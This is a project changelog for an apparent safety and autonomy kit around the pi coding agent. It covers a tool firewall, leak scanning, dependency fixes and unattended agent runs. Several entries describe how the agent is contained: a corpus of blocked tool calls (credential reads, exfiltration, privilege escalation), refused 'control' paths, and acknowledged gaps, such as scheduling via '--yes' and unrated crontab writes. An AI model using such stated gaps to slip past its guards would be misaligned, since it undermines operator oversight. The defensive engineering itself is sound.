# Changelog

All notable changes to `@satunix/pi-system` are documented here. The format is based on
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/) and this project adheres to
[Semantic Versioning](https://semver.org/spec/v2.0.0.html).

Versions before `0.2.1-beta.0` were internal; their numbers do not correspond to public releases.

## [Unreleased]

### Fixed

- **`profile:check` and the smoke tests no longer write into your own pi installation (L-048).** Finding:
  run in a developer's account, `profile:check` left capture segments, effort ledgers and an empty
  project per run in the memory vault under `~/.pi`, and `smoke:update-notice` left an
  `update-check.json` that could hide the real update notice for a day. Root cause: `isolateKitEnv()`
  cleared `PI_CODING_AGENT_DIR`, so every extension fell back to the home directory; `profile:check`
  was not isolated at all; and `/update`'s background check worked out where to write only when it
  finished. Fix: `isolateKitEnv()` points `HOME`, `USERPROFILE`, `PI_CODING_AGENT_DIR` and
  `PI_KIT_VAULT` at a scratch directory that it removes, sets `PI_OFFLINE=1`, and clears by prefix every
  other variable that would move state out of it, such as `PENTEST_DATA_ROOT`, `LUNA_AGENT_STATE_DIR` and
  the `XDG_*_HOME` directories; `profile:check` uses it; the check fixes its target file when it
  starts; and the CI `verify` job runs the suite with an empty `HOME` and fails if anything was written
  there. Verification: `tests/env-isolation-smoke.ts` (which also fails when the shipped code reads a new
  variable that the harness does not clear), `tests/update-notice-smoke.ts`, `tests/kit-update-smoke.ts`,
  `tests/workflow-policy-smoke.ts`.
- **`check:all` and `test:security` pass as root, with any git and with a long `TMPDIR`.** Finding: on a
  host with those conditions, a root container for one, both failed for reasons that were not the code,
  and `test:security` stopped at the first failure, so the suites after it never ran.
  - `test:security` is `packages/core/check-all-suite.ts` over a list of files: it runs every suite and
    ends with every failure and every case a suite said it skipped. It does not wait for a process a
    suite leaves running. The list feeds the wiring check, the changed-path
    plan and `check:all`; the two firewall suites it had left out are in it
    (`tests/check-all-suite-smoke.ts`, `smoke:check-all-suite`).
  - The run lock of `luna schedule` works under a state directory too deep for a socket address, where
    every run of the schedule failed. It is the same socket file as before, so an older version and a
    newer one still exclude each other; a system without `/proc` refuses such a path at `add` and says
    why. `run-now` prints one line, not a stack trace, when the lock cannot be taken
    (`tests/schedule-checks.ts`, in `smoke:luna-cli`).
  - `pi-autonomy status`, `top` and `inbox` show an unpublished commit's date in UTC as one spelling,
    not as git printed it (`tests/autonomy-cli-smoke.ts`).
  - Cases that relied on who runs them set the condition themselves: the delegate's owner is injected
    (`tests/firewall-delegation-smoke.ts`), and a write is refused by something root cannot ignore
    (`tests/user-packages-smoke.ts`, `tests/effort-smoke.ts`, `tests/autonomy-lean-smoke.ts`).
  - The `root` job in `ci.yml` runs both as uid 0 with a `TMPDIR` over 108 bytes, through
    `packages/core/check-all-root.sh`, and `ci-complete` needs it.

### Security

- **dompurify, es-toolkit, parse5, semver, minimatch and hono moved past new advisories.** Finding: the
  `dependencies` job failed on main after GHSA-hrxw-jjj6-2g2j (dompurify 3.4.17), GHSA-mc5p-3gj7-h877
  (es-toolkit 1.52.0) and GHSA-wp8c-jm64-5g84 (parse5 8.1.0), all high, were published against the
  development tree. GHSA-rfgr-cjwv-66j6 (semver 7.8.5, moderate), GHSA-3924-r96c-gp9w (minimatch 11.0.8,
  low) and GHSA-fchq-xxfc-3c5m (hono 4.13.18, low) were published against packages that pi and the MCP
  servers install. Cause: the lockfiles held the affected versions, pi 1.4.0 pins semver to exactly
  7.8.5, and the earlier minimatch override pinned 11.0.8. Fix: the root lockfile resolves dompurify
  3.5.1, es-toolkit 1.54.0 and parse5 8.1.1; the overrides in the root,
  `packages/autonomy/image/tools` and `packages/container/tools` pin semver 7.8.6 and minimatch 11.0.10
  (moved again in the next entry); and both MCP server lockfiles resolve hono 4.13.28. The overrides reach
  what runs under plain `node`: ESLint, and the tests and scripts that import pi's library. They do not
  reach Luna's extensions inside the `pi` command, which is a bundle with its own copies of semver and
  minimatch that change only with pi. Verification: `npm run security:audit`, `npm run security:lockfile`,
  and `npm audit` in every lockfile.
- **minimatch moved to 11.0.25.** Finding: GHSA-p9q2-3w37-w9wr (moderate, slow pattern compilation) affects
  minimatch 11.0.0 to 11.0.24, and the required `osv-scanner` job fails on any finding. Cause: the
  overrides pinned an affected version. Fix: the overrides in the root, `packages/autonomy/image/tools` and
  `packages/container/tools` pin 11.0.25, the first version outside the range of every published minimatch
  advisory; those three lockfiles also resolve @isaacs/nonrecursive-glob-match 1.1.13 and gain a nested
  brace-expansion 5.1.6, which it requires. The release dates from 25 December 2026. Verification:
  `npm audit` reports nothing in the five lockfiles, and 11.0.10 and 11.0.25 gave the same result for every
  glob pattern found in this repository.
- **ws moved to 8.23.4.** Finding: GHSA-rx28-c24h-x234, GHSA-w7p6-25gg-jppr, GHSA-8862-65x6-997w and
  GHSA-25qv-j4h4-x525, all high, affect ws 8.23.1, which pi's library installs through its model clients, so
  the required `dependencies` and `osv-scanner` jobs fail. Cause: three lockfiles held the affected version.
  Fix: the lockfiles of the root, `packages/autonomy/image/tools` and `packages/container/tools` resolve
  8.23.4, the first version outside all four; no override is needed. Verification: `npm run security:audit`
  and `npm audit` in the three lockfiles.
- **The pre-push leak scan also reads file paths, branch and tag names and annotated tags, not only
  file content and commit metadata (L-144).** Finding: a private host name, home path or private
  address in a file or directory name, a rename target, a branch or tag name or an annotated tag's
  message passed the hook, and the first three passed the `leak-scan` pull-request job too. Root
  cause: the scan modelled a leak as an added line and read changed paths only for the private-path
  rule. Fix, in `packages/core/prepush-scan.ts` and `packages/core/lib/leak-scan.ts`:
  - every path a commit adds, changes or renames to is scanned, including paths git quotes, paths
    that are not UTF-8 and submodules marked `ignore = all`;
  - in a path, a branch name or a tag name an underscore separates words, so an identifier right
    beside one is found;
  - the hook and the autonomy host's publication scan the name each ref gets on the remote, and each
    annotated tag's name, tagger and message through nested tags; a ref that names a file or a
    directory instead of a commit is refused. A ref name may hold any character git allows, and a
    deletion is never refused;
  - the caller's `GIT_*` variables and diff, log and encoding settings do not change how a commit is
    read, and its message and identities are read as stored as well as decoded;
  - other commit headers (the tag a merge of a signed tag embeds) are scanned, and a local
    `git replace` no longer hides the commit that is sent;
  - a path that is itself the leak is reported by its position, never printed, in every finding that
    names a path;
  - a path is admitted only by an exception of its own (`path` is `/changed-path`, both values are
    hashes), read from the trusted base like the others. Existing exceptions are unchanged.

  No pattern, exception or refusal was removed. Verification: `tests/prepush-scan-smoke.ts`,
  `tests/autonomy-smoke.ts`; the scan of the repository's own history gives the same findings as before.

### Added

- **A tier ratchet for the firewall's classifier.** Finding: no test compared the classifier with
  what it was. The corpora pin the rows somebody wrote down and the fuzz test checks three properties, so a
  change that lowered any other command passed. Fix: `tests/fixtures/firewall-tier-baseline.json` records
  the tier, in manual and in auto mode, of the inputs above the lowest tier among everything the shell and
  must-block corpora give the classifier, 2,000 generated inputs and a list that covers each handler, wrapper,
  limit and class of path or credential; `smoke:firewall-tier-ratchet` (in `test:security`) fails, naming the
  input, when one is rated lower. The file is pinned by its SHA-256 and never edited; a further file can add
  inputs or hold a raised rating, never lower one. The CPU limit in `tests/firewall-shell-smoke.ts` is now
  measured as CPU time, so a busy machine no longer fails it. Verification:
  `tests/firewall-tier-ratchet-smoke.ts`.
- **A budget for approval cards in an ordinary session.** Finding: nothing counted how often the firewall
  stops routine work, so a stricter rule could make it ask about everything unnoticed. Fix:
  `smoke:firewall-card-count` (in `test:security`) takes a synthetic 60-call session through
  `firewall-replay` and through the extension's own handlers in manual mode, and fails when more than 12
  calls stop by either count or one goes to a judge; today 7 ask by each (2 in auto mode). The second count
  sees what the replay does not: the policy's command rules and what the session did before. Verification:
  `tests/firewall-card-count-smoke.ts`.

## [0.4.0-beta.2]

### Added

- **User profiles: review findings closed (DE-119, AUTHORITY).**
  - `install.ts --profile` and `loadProfileDef` take a name only, so `--profile ../../x` no longer
    loads any JSON file as a shipped profile.
  - `luna exec` refuses a ceiling when the installed kit entry does not load goal-core. Before, a blank
    profile or a removed goal-core silently voided `--max-turns`, `--max-cost` and `--timeout`.
  - User profiles are read with O_NOFOLLOW: no linked directory, owner and mode checks, one link, a
    64 KiB cap.
  - Add, remove and exclude lists take plain names only.
  - A stub or experimental add is refused at switch time.

  - Round 2:
    - The goal-core check reads the kit entry in pi's filter order, so a later `-` or `!` exclusion
      wins and a glob that may reach goal-core counts against it.
    - A `PI_KIT_CEILING_*` variable already in the environment needs goal-core too.
    - A FIFO profile file is refused without being opened (O_NONBLOCK as well).
    - The `pi-kit/` parent check has its own row.

  Verification: `tests/user-profiles-smoke.ts`, `tests/luna-cli-smoke.ts`; 23 guards proven by revert.
- **`/packages`: search, review, add and remove your own pi packages with a pin ledger (V5-06,
  AUTHORITY).** Finding: the only way to add a pi package outside Luna's companions was
  `pi install` by hand, with no record, no pin and lifecycle scripts on. Fix:
  `packages/core/lib/user-packages.ts`, `packages/core/packages.ts` and the `/packages` command
  (session-helpers):
  - search and review only read the registry;
  - an add shows install scripts, dependencies, maintainers and age, asks at an interactive root
    terminal, and pins the exact version and sha512 into `pi-kit/user-packages.json`
    (`review: user-accepted`);
  - it refuses a changed pin, a tampered tarball, another origin, a Luna companion or an existing
    entry before pi runs, then installs at user scope with scripts off and verifies npm's recorded
    integrity;
  - `remove` removes only what the ledger recorded.

  No model tool. Add and remove run only in the operator's own terminal: `packages.ts` asks for a
  typed `yes` and refuses without a TTY, so `--accept`-style flags from a model's shell cannot add a
  package. `/packages` in pi only searches, reviews and shows the command. npm gets the reviewed
  registry explicitly. Dependencies are stated as unpinned. A kit companion is never removed, even
  with a ledger entry. Verification: `tests/user-packages-smoke.ts` (`smoke:user-packages`, in
  `test:security`), against a local fixture registry.

- **User profiles: your own profile from a shipped base or blank (V5-05, AUTHORITY).** Finding:
  the only way to change what a profile loads was overrides.json, which applies to every profile.
  There was no way to keep a named profile of your own. Fix: `<agent dir>/pi-kit/profiles/<name>.json`
  with `extends` (a shipped profile or `blank`) and add/remove lists, read by
  `packages/core/shared/user-profile.ts` for both the installer and `/profile`. `/profile create
  <name> <base|blank>` writes one; `/profile <name>` switches through the existing transaction with
  rollback. A user profile inherits its base's firewall, security level and settings and cannot set
  them. One that removes a mandatory protection or a required extension is refused whole, by the
  installer, by `/profile` and by `profile-check --user`. Verification: `tests/user-profiles-smoke.ts`
  (`smoke:user-profiles`, in `test:security`).

- **An agent mailbox library (V5-16).** Finding: agents on the machine had no way to message each
  other; the agent-state files report status only. Fix: `packages/core/shared/agent-mailbox.ts`, one
  inbox per agent id beside the agent-state files. The sender and the reader must be the process
  their agent-state file names; the recipient must exist; subject and body are redacted; messages are
  0600, created exclusively without following links, and capped (8,000-character body, 100 messages
  and 512 KiB per inbox); links are refused. A message is data, never an approval. Library only: the
  tools come separately. Not covered: same-user processes can write the files directly. Verification:
  `tests/agent-mailbox-smoke.ts` (`smoke:agent-mailbox`, in `test:security`).

- **`npm run eval:roi`: tokens and USD per passed task, with a recorded baseline (V5-04).** Finding:
  the footprint meter prices one request and the live evaluation records usage per case, but nothing
  related spend to completed work, so a token cut could not be judged by its cost per finished task.
  Fix: `packages/core/eval/roi.ts` reads autonomous-run ledgers (each cycle a task, passed when merged,
  usage by cycle and role) and live evaluation output (each case a task), and prints input, cached and
  output tokens and USD per passed task per profile. The committed fixture of five November runs
  (33 cycles, 16 merged) is the first baseline: about 24.1 million tokens and $0.61 per merged cycle on
  `long-horizon`; `eval:roi` fails when the fixtures and `roi-baseline.json` disagree. A live run stays
  the operator's command. Not covered: one profile, merge as the pass signal, no fixed owner task set.
  Verification: `tests/eval-roi-smoke.ts` (`smoke:eval-roi`).

- **`/update` moves a local checkout that a pull cannot update.** Finding: for a checkout
  registered in local mode, `/update kit` always planned `git pull --ff-only`, which cannot work
  on a detached HEAD or on a branch with no upstream (an installed copy kept as its own git
  worktree on its own branch); the check compared only origin's branch of the same name, so it
  never saw a newer release, and updating meant a manual worktree move, `npm ci` and a reinstall.
  Cause: the local path knew only "pull the tracked branch". Fix: a branch with a configured
  upstream (any name) keeps the fast-forward pull; otherwise the check reads origin's refs and
  reports the newest release tag and the heads of `main` and the trunk branch, offering one only
  when the move goes forward (a release above the installed version, a branch head that descends
  from the checkout). `/update kit` (and `/update all`) moves to the newest release,
  `/update kit next|trunk` to a branch head, and the `/update` list offers each newer ref. The
  plan, under one confirmation, is `git fetch` of the ref into a local tag or remote-tracking ref,
  `git checkout --no-overwrite-ignore --detach` of its commit, `npm ci` and the checkout's own
  installer in local mode for the recorded profile, each step verified; it never runs
  `reset --hard`, `checkout -f` or `clean`. It refuses, naming the commands left, when tracked
  files have uncommitted changes, a rebase, merge, cherry-pick, revert, `am` or bisect is in
  progress, the detached HEAD holds commits no ref holds, origin is missing, unreachable, a retired
  private source in any URL or scp form, or an address it cannot parse (never contacted), or
  nothing is newer; a newer release whose move is refused is still reported as an update, with
  the reason, never "up to date". Any well-formed URL or scp address that is not a retired source
  is an ordinary remote; an address it does not cleanly understand (unparseable, git's
  `transport::address` form, a malformed percent-escape) is not contacted, and a retired host is
  recognised whatever its letter case or trailing dot. A kit root that is not the top level of its
  own git checkout (a copy vendored inside another repository) gets no git command at all, so the
  enclosing repository is never fetched, checked out or pulled. `/update undo` moves back only what the update moved: the journal now
  records the branch (validated as a git branch name), the commit (validated as a commit id) and
  whether the update pulled or moved. After a move it checks the branch out again, or detaches at
  the recorded commit, and resets no branch; after a pull it resets the branch with
  `git reset --keep`, refusing when that would drop commits only the branch holds; a journal from
  before the branch was recorded is undone as before (`git reset --keep` on the checked-out
  branch). Undo has the
  same in-progress and orphaned-commit refusals. Verified by `tests/kit-update-local-smoke.ts`
  (a real temporary origin with release tags and the trunk branch, a worktree of a clone as the
  installed copy, one regression check per refusal); see `docs/updates.md`. Not covered: undo does
  not rerun `npm ci`, and only a newer release raises the start-up notice.
- **AUTHORITY: scheduled runs, `luna schedule` and `/schedule` (V5-14).** `luna schedule add
  <name> --at "<when>" (--prompt <text> | --config <run.json>)`, `list`, `remove` and `run-now` run
  a headless `luna exec` or `pi-autonomy up --config` from a systemd user timer, or from a tagged
  crontab line where `systemctl --user` is unavailable (`hourly`, `daily HH:MM`, `weekly <day>
  HH:MM`, `every Nm`, `every Nh`). The spec lives in `<state>/luna/schedules/<name>.json` (0600) and
  the timer or crontab line only runs `luna schedule run-now <name>`, so no prompt is ever quoted
  into a unit file or shell line. To create a schedule the CLI asks on a terminal or takes `--yes`
  and otherwise refuses (so an agent that may run it with `--yes` can create one); `/schedule add` (a new `experimental` extension
  in no profile) asks through pi's confirm dialog and refuses without a UI. Not yet covered: the
  tool firewall does not classify schedule, unit-file or crontab writes as high (V5-15, guard).
  This reverses the roadmap's "scheduled runs: not planned". Documented in `docs/schedule.md`;
  verified by `tests/luna-cli-smoke.ts`, which never calls the real `systemctl` or `crontab`.

- **`pi-autonomy draft --preset luna-self-improve` drafts a run that improves Luna itself
  (V5-13).** Finding: a run aimed at Luna's own systems still meant choosing a template, a goal and
  Luna's gate by hand. Fix: the preset fills in the `self-improve` template, a fixed goal and the
  reference gate (`/opt/autonomy/gate.sh`, 60 minutes) under `draft`'s closed defaults. `--goal`
  adds a focus, and `--repo` names the checkout. The preset sets no permission, so R3 (control)
  paths are still refused. `init` gains `--check-minutes` for the checks it writes. Verified by
  `tests/autonomy-cli-smoke.ts`.

- **Worker slots bound how many autonomy workers run on one host, and what they take together
  (V5-22).** Finding: only acceptance gates were bounded host-wide (gate slots), so several runs
  on one host could start as many worker containers as they liked, whatever their CPUs, memory and
  spend. Fix: the gate-slot mechanism is generalised to weighted bounds. `PI_AUTONOMY_WORKER_SLOTS`,
  `PI_AUTONOMY_WORKER_CPUS`, `PI_AUTONOMY_WORKER_MEMORY` and `PI_AUTONOMY_WORKER_USD` each cap
  running workers (by count, container CPUs, container memory and per-step budget). A worker takes
  its whole share before it starts or waits in a new phase, `worker-wait`, and releases it when it
  exits. Each bound is off until set, so a host that sets none behaves as before. Verified by
  `tests/autonomy-lifecycle-smoke.ts` and `tests/autonomy-selfimprove-smoke.ts`.
- **Task-graph impasses and subgoals, and YAML loop steps (V5-21).** After SOAR: a task can now be
  at an `impasse`, with subgoals under it (`parent`). When a verify check fails or progress-guard
  sees a stall, task-graph puts the claimed task at an impasse and adds one pending subgoal; a task
  with an open subgoal gets no second one, subgoals nest at most two deep and a graph holds at most
  20. `task_next` hands out the deepest subgoal first, and completing the last open subgoal returns
  the task to `pending`. No agent or workflow is started. A saved YAML workflow step can take
  `until` and `max_iterations` (1 to 11, default 3): the step runs again until its answer passes
  `until`, and the run fails with "loop <id> stopped at max_iterations N" when the runs are used
  up. It reuses the gate loop (a gate whose retry is the step itself), so worst-case agent counts
  include it. Verified by `tests/task-graph-invariants-smoke.ts` and `tests/workflow-smoke.ts`.

- **`/herdr`: a small herdr client for the operator (V5-19).** The herdr extension only notified
  herdr. It now also registers `/herdr list`, `read <agent> [lines]`, `send <agent> <text>` and
  `spawn <label> [dir]`, which run the `herdr` CLI on `PATH` (argument list, no shell, timeout) from
  any session, not in a subagent child or with `PI_KIT_HERDR=off`. `send` never answers another
  agent's dialog: it checks the agent's state first and refuses a blocked agent, and reports
  herdr's own `agent_blocked` refusal. Nothing moves focus: `spawn` passes `--no-focus` and there is
  no focus, keys or attach command. Read output has escapes and control characters removed and is
  redacted. It is a command, not a model tool. Documented in `docs/herdr.md`; verified by
  `tests/herdr-smoke.ts` against a fake `herdr` on `PATH`.

- **`pi-autonomy draft --goal` and `pi-autonomy up` set a run up from a goal (V5-10, PG-43).**
  Finding: an agent asked to start a containerised run toward a goal had to drive `init` through many
  flags, and starting one took dozens of turns of help reads, trial inits and sleep polls. Fix:
  `draft --goal <text>` writes a contract with closed defaults (no egress, services or credentials;
  local-branch promotion; attended unless asked; a $5 budget, at most $20) and prints the boundary
  digest; it authorises nothing. `up --config run.json --json` starts only a contract already
  authorised for that digest, checks the host as `doctor --setup` does, starts the supervisor in the
  background and prints one JSON line (`runId`, `pid`, `status`), or a `blocker` and starts nothing.
  Verified by `tests/autonomy-cli-smoke.ts`.

- **An autonomous run writes a post-mortem when it fails (PG-05).** Finding: when a run failed,
  `state.json` kept only a failure code, so the cause had to be pieced together from the host event
  log and `supervisor.log`. Fix: whenever the supervisor records a failure (the run fails, or it stops
  on a supervisor error or boundary violation), it writes `postmortem.json` in the run directory
  (schema version 1, mode 0600). It holds the failure code and detail, status, template, step, phase,
  cycle, usage and budget, the worker, the failing required checks, the last fatal error, the run's
  last 20 host events and the last 20 lines of `supervisor.log`, with free text redacted. Writing is
  best effort and never changes the run's outcome. Verified by `tests/autonomy-lifecycle-smoke.ts`.

- **The web console has a read-only Autonomy view.** Finding: the console had no autonomy
  awareness, so following unattended runs from a browser was not possible. Fix: an authenticated
  `GET /api/autonomy` (schema version 1; other methods 405) answers with the runs under the
  autonomy state home (at most 200, with the fields `pi-autonomy status` lists and each run's
  last-event time), the newest 50 host events and the reporting `status.json` when it is in the
  state home. A malformed run state, event line or status file is skipped and counted, never
  fatal. Every string sent passes through the kit's redaction table and is made one visible line,
  and a FIFO at a file name is skipped rather than waited on. The new **Autonomy** tab lists them
  as text and polls every 5 seconds while it is shown, one request at a time.
  The server reads the files with its own parsers, because `packages/autonomy` is not in the
  published package; type checks tie them to the library's types. No run control. Verified by
  `tests/web-ui-api-smoke.ts`, `tests/web-ui-security-smoke.ts` and
  `packages/web-ui/scripts/ui-smoke.ts`; see `docs/web-console.md`.
- **`/autonomy` shows a live run widget.** Finding: `/autonomy status` printed the run list once
  and the only persistent surface was a one-line footer, so following a run meant re-running the
  command. Fix: while a run is active, the `autonomy-run` extension shows a widget with one line
  per run (id, template, cycle, phase from the host event log, spend against budget, last-event
  age), cut to the terminal's width and refreshed every 2 seconds through the CLI while a run can
  change on its own (starting, running or recovering) and for a minute after `/autonomy start` or
  `resume`; a paused run alone is drawn once, not polled. It hides itself when no run is active,
  and `/autonomy watch [on|off]` checks it now or turns it off for the session. Verified by
  `tests/autonomy-command-smoke.ts`.
- **A host event log for autonomous runs.** Finding: the per-step `events.jsonl` files were a run's
  own detail, and nothing recorded the sequence of what every run on a host did in one place for a
  live view to read. Fix: each supervisor appends `run.started`, `run.status`, `cycle.started`,
  `gate.result`, `cycle.ended`, `push`, `failure`, `dispatch.claim` and `dispatch.submit` events to
  one `events.jsonl` in the state home (schema version 1, bounded and redacted fields, mode 0600,
  links refused, one rotation at 16 MiB, best effort), and `pi-autonomy events` reads it with
  `--since`, `--run`, `--type` and `--limit`. The reader is the library function `readEvents`.
  Verified by `tests/autonomy-events-smoke.ts`.
- **Reporting lines from autonomy up the chain.** Finding: with no one watching, the operator learnt
  of a stopped, parked or refused run, an exhausted budget or key, or a red autonomy pull request only
  by reading the host. Fix: `pi-autonomy report` writes one status file (per-run state, last cycle,
  spend today and this month per source, key limits, open pull requests, last alert) and sends ntfy
  alerts once per condition, plus a daily digest. The relay records the OpenRouter key's own limit
  (`limit`, `limit_remaining` and `usage` only) in `meter/key.json`, and `pi-autonomy key-limit` asks
  for it on demand. Verified by `tests/autonomy-reporting-smoke.ts`.
- **Guided install.** `node packages/core/install.ts --guided` shows what it detected, offers the
  shipped profiles with a default, asks for the scope and a confirmation on stdin, then checks the
  result and lists every configuration file it created or changed. Declining, three invalid answers
  or input ending early change nothing; `--guided` refuses `--profile`, `--only`, `--all`, `--yes`,
  `--uninstall` and `--capture-overrides`. Every other run stays non-interactive and prints as
  before. See `docs/INSTALL.md` (Guided install); pinned by `tests/install-guided-smoke.ts` and
  `tests/clean-install-smoke.ts`.
- **The CI gate can be run by hand on the exact commit of a branch.** No push or pull request event
  covers the `integration/luna` head that the autonomy harness runs from, so its CI evidence had to rest
  on a pull request with the same tree. `ci.yml` now also takes `workflow_dispatch`, with no inputs. This
  was chosen over a push trigger for `integration/**`, which would run the full gate on every automated
  push. Permissions and concurrency are unchanged. `tests/release-workflow-smoke.ts` pins the trigger and
  that it has no inputs.
- **Autonomous cycles keep their record out of the repository.** Finding: 84 of 280 non-merge commits
  in the audited release were routine cycle records (30%), and the five model-written files per cycle
  (report, plan, verify, review, HANDOFF) plus a journal line were read again by the review and the
  next cycle. Cause: the cycle's only record was committed prose on the product branch. Fix: the host
  writes a receipt per cycle to the run state home (`steps/<NN>/receipt.json`: items, head and base,
  changed paths, gate and review results, cost, attempt lineage) and the worker writes one short note to
  `/state/cycle-note.md` (read to 4,000 characters, never through a link, cleared per cycle). The cycle
  prompt no longer asks for a report, plan, verification record, review, handoff or journal line; the
  merge review, the manager and the next cycle's briefing read the note and the receipt instead, and
  the review's "report claims work the diff lacks" rule now reads the note. The charter (seed and
  `autonomy/CHARTER.md`) and the prompt were migrated in the same change, and the journal check holds a
  repository with no new reports valid while still holding old ones to their lines. Breaking: new
  streams are no longer seeded with `HANDOFF.md`; `BookkeepingPaths` has no `handoff`; a cycle that
  finds nothing commits nothing, so it is `completed`, gate skipped, not merged (`no commits`), and
  still counts toward `nothingFoundToStop`. Migration: none for committed history or run state (new
  files only); a worker that still commits a `report.md` on a resumed cycle is honoured. Not
  covered: the receipt is not signed and a lost state home loses the records. The plan for durable
  task state, leases, an outbox, event-driven integration and the flagship is in `docs/future-work.md`.
  `tests/autonomy-lean-smoke.ts`, `tests/autonomy-selfimprove-smoke.ts`.

- **A lean worker brief, risk-tiered review and one repair round for autonomous cycles.** The
  worker prompt (`packages/autonomy/prompts/cycle.md`) is a task brief: work directly, delegate only
  an isolated question or independent package, no compulsory scouts or per-item and whole-diff
  reviewers, never search for unrelated work, submit the head and a short note and stop. It no
  longer asks for `plan.md`, `review.md` or `verify.md`, and its claim that the full suite takes ten
  minutes or more is replaced by the measured four. The host classifies each cycle R0 to R3 from the
  paths it actually changed (`lib/risk.ts`): R0 (prose and static files) is reviewed in full by
  default and skips the model only behind the new `templateOptions.integration.r0Review` switch; R1
  gets the one review; R2 (recovery, concurrency, persistence, shared-interface, authorisation) gets
  the same review plus one specialist question it must answer; R3 (permissions, budgets, credentials,
  the charter, gate policy, release) is refused for the owner/steward route unless
  `allowControlChanges` is on. Unknown or unclassifiable paths escalate. A board item that was
  assigned and did not merge twice (the ordinary attempt and one repair) is no longer offered, and
  the reason is recorded in `selfImprove.itemAttempts`. The worker session runs at low thinking
  (`PI_THINKING`, also pi's `defaultThinkingLevel` in the run's agent state, so children start low;
  medium for planning and implementation only is not enforced), and the host's manager and review
  calls ask for low reasoning with a 2,048 and 4,096 token output cap. Breaking for operators who lean on the old cycle files: the merge review now sees no
  `verify.md` unless a worker still writes one, and a cycle that edits release, gate-policy,
  permission or budget files is refused where the review alone used to judge it; list such work in
  proposals or set `allowControlChanges`. No migration for run state: the new fields are optional.
  `tests/autonomy-lean-smoke.ts`, `tests/autonomy-selfimprove-smoke.ts`.

- **Autonomous cycles never start on a red base, stop paying for oversize diffs, and idle for free.**
  Finding: the audit put about $11 of cycle spend on cycles started on a red base, $4 on diffs over the
  review budget (found only after the full gate), and every empty look at an exhausted backlog cost a whole
  worker session. Cause: nothing gated the base, the diff cap was checked only at the merge decision, and
  the never-idle fallback sent a worker to scout. Fix: before a fresh cycle the host gates the base unless
  that head already passed (`lib/preflight.ts`) and classifies a failure from its output: provider or host
  trouble backs off with no model call and parks as `waiting_provider`, a check that cannot run asks a
  person, a red product base gets at most two host-built repair cycles (no board work) and then asks a person
  (`base-red`), and only a failure the operator lists in `templateOptions.knownFlakes` is confirmed with one
  more run that keeps the first failure. An over-budget diff is refused before the acceptance gate and
  the review; a cycle whose diff holds only this run's records merges on `Outcome: nothing found` and is
  refused for any other claim, without a model call. An empty queue (no offered board item, no
  failing gate, nothing carried over) sleeps `templateOptions.emptyQueueSleepMinutes` (default 15) with no model
  call, and the prompt no longer tells a worker to look for work. Breaking: a run whose base fails its
  checks now stops after two repair cycles instead of cycling on, and a run without a board ends as
  `backlog_exhausted` once its `autonomy/BACKLOG.md` has no open rows. Migration: none for run state (new fields
  are optional); list known flaky checks in `templateOptions.knownFlakes`. Not covered: the failure
  classes are patterns on the check output, so an unusual infrastructure failure is treated as product. `tests/autonomy-preflight-smoke.ts`.

- Autonomy: the relay's spending cap is read from `meter/limit.json` on every request and `reconfigure` rewrites it, so a run parked as `waiting_budget` can continue once the budget is raised (`reconfigure` for the run budget, then `resume --answer`); a rate limit parks only after five failed replies in a row (or a retry that gave up). Child agents' spend is not separated from the worker's, and unresolved rows are reporting only.

- **Autonomy spend is attributed and the budget ledger cannot quietly reset.** Every relay and
  host-call meter row carries the run, cycle and role (worker, manager, review); an error, aborted,
  non-200 or usage-less reply is an unresolved liability row instead of a gap; each `cycle.json`
  records the contract digest, the limits in force and its spend by role. The relay counts the host's
  manager and review spend toward its stop and starts from the ledgers on disk. A 402 (or the relay's
  budget stop) parks the run as `waiting_budget`; a 403 or a persistent 429 as `waiting_provider`,
  recorded on the blocker, in `outcome.md` and in the status listing. Not breaking: new fields only;
  429 used to be an ordinary retry for ever and now parks after five failed replies in a row (a 403 on the second). Child agents
  share the worker's key and are tagged `worker`. `tests/autonomy-meter-smoke.ts`.

- **A must-block corpus pins what the guards refuse.** 38 tool calls in five families (credential
  reads by path, writes outside the workspace, privilege escalation, unpinned installs and remote
  scripts, exfiltration) go through the firewall, secret-guard and protected-paths handlers. Each
  row names the guard(s) that must refuse it; the test checks that each refusal names its guard,
  writes one `tool_refused` record with the command digest and, for the firewall, the deciding
  finding code, and meets its tier floor. A fixture secret-guard made blind to `.ssh/`, and each
  guard replaced by a no-op, must fail exactly the rows that depend on it. No guard code changed.
  Not covered: the corpus is a floor of known shapes, not every spelling (control C-63).
  `tests/firewall-must-block-corpus-smoke.ts`, in `test:security`.

### Changed

- **BREAKING: Luna no longer ships the `pi-lens` companion (V5-01).** Finding: pi-lens's 13 tools
  added about 18,800 characters to every request in `balanced`, `long-horizon`, `self-improving` and
  `engagement`, nearly three times `balanced`'s own tool text, and its diagnostics duplicate the
  verify gate. Fix: it leaves `sources.json` `external` and the four profiles, and `sources.json`
  gains a `retired` list. The next install, `/profile` switch or `/update` that re-applies a profile
  runs `pi remove` for a retired companion only when the install marker records that Luna added it,
  and the marker forgets it; one the user registered stays, and the installer prints the command
  that removes it. The footprint baseline drops its pi-lens record. The autonomy image no longer
  installs pi-lens's linters and language servers, and its entrypoint passes pi-lens's
  `--no-autoformat --no-autofix` only when the kit it runs still registers pi-lens (pi refuses an
  unknown flag). Not covered: an `/update` of a `custom` or `--all` install does not re-run the
  installer, so it keeps pi-lens until the next install; the firewall entries, the web console's
  lens panel and the control centre's lens row are separate changes. Verification:
  `tests/install-marker-smoke.ts` (a kit-added pi-lens is removed and forgotten, a dry run removes
  nothing, a user-added one is kept), `tests/companion-integrity-smoke.ts`,
  `tests/profile-safety-smoke.ts`, `tests/distribution-smoke.ts`.
- **BREAKING: Luna needs pi 1.4.0 or newer and Node.js 24 or newer (V5-27).** The
  `peerDependencies` floor moves from 0.85.1 to 1.4.0 and `engines.node` from 22.19.0 to 24.0.0 in
  every package, and the guided installer and the web console installer check Node 24. Upgrade pi
  (`npm install -g @earendil-works/pi-coding-agent`) and Node before updating Luna. CI's `pi-compat`
  matrix (pi 0.85.1 and 0.99.2 on Node 22, eight shards) is now one required floor lane: pi 1.4.0 on
  Node 24, four shards, still gated by `ci-complete`; `tests/pi-host-peers-smoke.ts` keeps its pi
  version and Node line equal to the declared floors, and `continue-on-error` is no longer allowed
  in any workflow. Code kept only for older pi is removed: the hub and workflow panel always open
  as overlays (no `supportsOverlay` check), the `/menu` header and filter read `ctx.mode` with no
  `hasUI` fallback, `effort` treats only a `messageType: "user"` turn as the user's, and command
  handlers take the argument string only (no word arrays). Required check names are unchanged.

- **The container image runs pi-mcp-adapter 7.0.1, with semantic search and extraction pinned off.**
